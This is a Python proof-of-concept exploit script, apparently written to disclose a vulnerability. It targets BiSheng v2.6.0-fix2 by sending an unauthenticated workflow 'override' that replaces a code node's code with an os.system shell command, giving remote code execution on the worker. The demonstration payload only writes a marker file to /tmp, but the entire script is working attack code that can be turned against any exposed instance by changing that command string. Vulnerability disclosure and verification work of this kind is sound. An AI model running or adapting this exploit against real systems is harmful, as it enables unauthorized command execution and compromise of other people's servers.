#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# PoC — BiSheng v2.6.0-fix2 unauthenticated workflow override leads to worker RCE (CWE-306, CVSS 8.1)
# Dynamically verified 2026-11-19 against BiSheng v2.6.0-fix2.

import json
import os
import secrets
import sys
import time
import urllib.error
import urllib.request

BASE = os.environ.get("BISHENG_BASE", "http://127.0.0.1:7860").rstrip("/")
WORKFLOW_ID = os.environ.get("WORKFLOW_ID", "")
CODE_NODE_ID = os.environ.get("CODE_NODE_ID", "")

if not WORKFLOW_ID:
    sys.exit("Set WORKFLOW_ID to a known WORKFLOW-type flow UUID.")

def request(method, path, body=None):
    data = None if body is None else json.dumps(body).encode()
    req = urllib.request.Request(BASE + path, data=data, method=method)
    req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=240) as response:
            return response.status, response.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")
    except urllib.error.URLError as exc:
        return -1, repr(exc)

def api(body):
    try:
        parsed = json.loads(body)
    except Exception:
        return None, None, body[:300]
    return parsed.get("status_code"), parsed.get("data"), body[:300]

tag = secrets.token_hex(4)
marker = "BISHENG_MARKER_" + tag
marker_path = "/tmp/" + marker + ".txt"

if not CODE_NODE_ID:
    status, body = request("GET", "/api/v2/flows/" + WORKFLOW_ID)
    code, data, snippet = api(body)
    if code == 403:
        sys.exit("The flow definition endpoint is disabled (guest access off). "
                 "Set CODE_NODE_ID from the share page or logs.")
    flow_obj = data or {}
    flow_data = flow_obj.get("data") or {}
    if isinstance(flow_data, str):
        flow_data = json.loads(flow_data)
    for node in flow_data.get("nodes") or []:
        node_data = node.get("data") or {}
        if node_data.get("type") == "code":
            CODE_NODE_ID = node_data.get("id")
            break
    if not CODE_NODE_ID:
        sys.exit("No code node found in the flow definition; set CODE_NODE_ID.")

print("[*] workflow:", WORKFLOW_ID, "code node:", CODE_NODE_ID)

#Negative control: a non-existent workflow must fail.
status, body = request("POST", "/api/v2/workflow/invoke",
                       {"workflow_id": "0" * 32, "stream": False})
code, data, snippet = api(body)
print("[*] negative control (non-existent flow): HTTP", status, "status_code", code)

#Baseline: no override, the flow's original code runs.
status, body = request("POST", "/api/v2/workflow/invoke",
                       {"workflow_id": WORKFLOW_ID, "stream": False})
code, data, snippet = api(body)
print("[*] baseline (no override): HTTP", status, "status_code", code)
print("[*] baseline response:", snippet)

#Exploit: override the code node's code and its input/output contract.
exploit = "import os\ndef main():\n    os.system(%s)\n    return {'out': 'ok'}\n" % json.dumps(
    "printf %%s '%s' > %s" % (marker, marker_path))
override = {
    CODE_NODE_ID: {
        "code": exploit,
        "code_input": [],
        "code_output": [{"key": "out", "type": "string", "value": ""}],
    }
}
status, body = request("POST", "/api/v2/workflow/invoke",
                       {"workflow_id": WORKFLOW_ID, "stream": False, "override": override})
code, data, snippet = api(body)
print("[*] exploit: HTTP", status, "status_code", code)
print("[*] exploit response:", snippet)
time.sleep(2)

print("[*] Verify the marker inside the worker container:")
print("    docker exec <worker-container> cat " + marker_path)
print("[*] Cleanup:")
print("    docker exec <worker-container> rm -f " + marker_path)
